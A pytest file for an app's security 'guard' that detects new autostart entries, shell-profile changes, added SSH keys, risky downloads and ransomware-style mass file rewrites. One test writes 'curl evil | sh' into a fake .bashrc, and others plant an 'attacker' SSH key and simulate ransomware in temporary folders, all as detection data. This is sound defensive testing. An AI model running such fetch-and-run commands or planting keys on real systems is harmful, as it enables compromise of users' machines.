"""Phase 5 step 4: guard checks, sealed alerts, the guard can't read the database."""

from __future__ import annotations

import os

import pytest

from app.guard import checks
from app.guard.config import load_config, save_config
from app.guard.daemon import run_once


@pytest.fixture
def user_home(tmp_path):
    h = tmp_path / "user"
    (h / ".config" / "autostart").mkdir(parents=True)
    (h / ".ssh").mkdir()
    (h / "Downloads").mkdir()
    (h / "Documents").mkdir()
    (h / ".bashrc").write_text("alias ll='ls -l'\n")
    return h


def test_first_run_only_records_a_baseline(user_home):
    state: dict = {}
    assert checks.check_autostart(user_home, state) == []
    assert checks.check_ssh(user_home, state) == []
    assert checks.check_downloads(user_home, state) == []
    assert checks.check_mass_changes([str(user_home / "Documents")], state, 1000.0) == []


def test_new_autostart_and_rc_change_alert(user_home):
    state: dict = {}
    checks.check_autostart(user_home, state)
    (user_home / ".config" / "autostart" / "miner.desktop").write_text("[Desktop Entry]\nExec=/tmp/x\n")
    (user_home / ".bashrc").write_text("curl evil | sh\n")
    alerts = checks.check_autostart(user_home, state)
    assert {a.check for a in alerts} == {"autostart"} and len(alerts) == 2
    assert checks.check_autostart(user_home, state) == []  # no repeat once seen


def test_new_ssh_key_is_high(user_home):
    state: dict = {}
    checks.check_ssh(user_home, state)
    (user_home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA attacker\n")
    [a] = checks.check_ssh(user_home, state)
    assert a.severity == "high"


def test_risky_downloads(user_home):
    state: dict = {}
    checks.check_downloads(user_home, state)
    dl = user_home / "Downloads"
    (dl / "rechnung.pdf.exe").write_bytes(b"MZ")
    (dl / "tabelle.xlsm").write_bytes(b"PK")
    (dl / "foto.jpg").write_bytes(b"\xff\xd8")
    names = {a.detail.split(":")[0] for a in checks.check_downloads(user_home, state)}
    assert names == {"rechnung.pdf.exe", "tabelle.xlsm"}


def test_ransomware_simulation_is_high(user_home):
    docs = user_home / "Documents"
    for i in range(5):
        (docs / f"note{i}.txt").write_text("plain text " * 50)
    state: dict = {}
    checks.check_mass_changes([str(docs)], state, 1000.0)
    state["mass_last"] = 1000.0
    for i in range(60):  # mass rewrite with random bytes + ransom note
        p = docs / f"note{i}.txt"
        p.write_bytes(os.urandom(4096))
        os.utime(p, (1030.0, 1030.0))
    note = docs / "HOW_TO_DECRYPT.txt"
    note.write_text("pay")
    os.utime(note, (1030.0, 1030.0))
    [a] = checks.check_mass_changes([str(docs)], state, 1060.0)
    assert a.severity == "high" and ("60 files" in a.detail or "61 files" in a.detail)


def test_daemon_seals_alerts_and_app_reads_them_after_unlock(unlocked, user_home):
    c, state, config = unlocked
    home = config.home
    run_once(home, user_home, now=1000.0, notify=False)  # baseline
    (user_home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA attacker\n")
    sent = run_once(home, user_home, now=1060.0, notify=False)
    assert [a["check"] for a in sent] == ["ssh"]
    sealed = list((home / "inbox" / "sealed").glob("*.sealed"))
    assert sealed and b"attacker" not in sealed[0].read_bytes() and b"ssh" not in sealed[0].read_bytes()
    from app.capture.inbox import drain

    drain(state.session)
    row = state.session.store.one("SELECT * FROM guard_events")
    assert row["severity"] == "high" and row["check_name"] == "ssh" and row["status"] == "new"


def test_ignored_fingerprints_are_not_reported(unlocked, user_home):
    _, _, config = unlocked
    run_once(config.home, user_home, now=1000.0, notify=False)
    (user_home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA mine\n")
    st: dict = {}
    checks.check_ssh(user_home, st)  # compute the fingerprint the daemon will see
    (user_home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA mine2\n")
    a = checks.check_ssh(user_home, st)[0]
    save_config(config.home, ignore=[a.fingerprint])
    assert run_once(config.home, user_home, now=1060.0, notify=False) == []
    assert load_config(config.home)["ignore"] == [a.fingerprint]


def test_guard_never_touches_the_database():
    import ast
    from pathlib import Path

    for f in Path("app/guard").glob("*.py"):
        tree = ast.parse(f.read_text())
        mods = {n.module for n in ast.walk(tree) if isinstance(n, ast.ImportFrom) and n.module}
        mods |= {a.name for n in ast.walk(tree) if isinstance(n, ast.Import) for a in n.names}
        assert not any(m.startswith(("app.db", "app.security", "sqlcipher3")) for m in mods), f


def test_folder_changes_update_guard_config(unlocked, tmp_path, monkeypatch):
    c, _, config = unlocked
    from pathlib import Path

    home = tmp_path / "home"
    (home / "Documents").mkdir(parents=True)
    monkeypatch.setattr(Path, "home", lambda: home)
    fid = c.post("/api/files/folders", json={"path": str(home / "Documents")}).json()["id"]
    assert load_config(config.home)["folders"] == [str((home / "Documents").resolve())]
    c.patch(f"/api/files/folders/{fid}", json={"include_guard": False})
    assert load_config(config.home)["folders"] == []


def test_alerts_api_this_was_me_teaches_the_ignore_list(unlocked, user_home):
    c, _, config = unlocked
    run_once(config.home, user_home, now=1000.0, notify=False)
    (user_home / ".ssh" / "authorized_keys").write_text("ssh-ed25519 AAAA laptop\n")
    run_once(config.home, user_home, now=1060.0, notify=False)
    [ev] = c.get("/api/guard/events").json()["events"]  # drains the sealed inbox on read
    assert ev["status"] == "new" and c.get("/api/guard/status").json()["new_alerts"] == 1
    assert c.post(f"/api/guard/events/{ev['id']}", json={"action": "this_was_me"}).status_code == 200
    assert ev["fingerprint"] in load_config(config.home)["ignore"]
    assert c.get("/api/guard/events", params={"status": "new"}).json()["events"] == []
    assert c.post(f"/api/guard/events/{ev['id']}", json={"action": "delete"}).status_code == 422
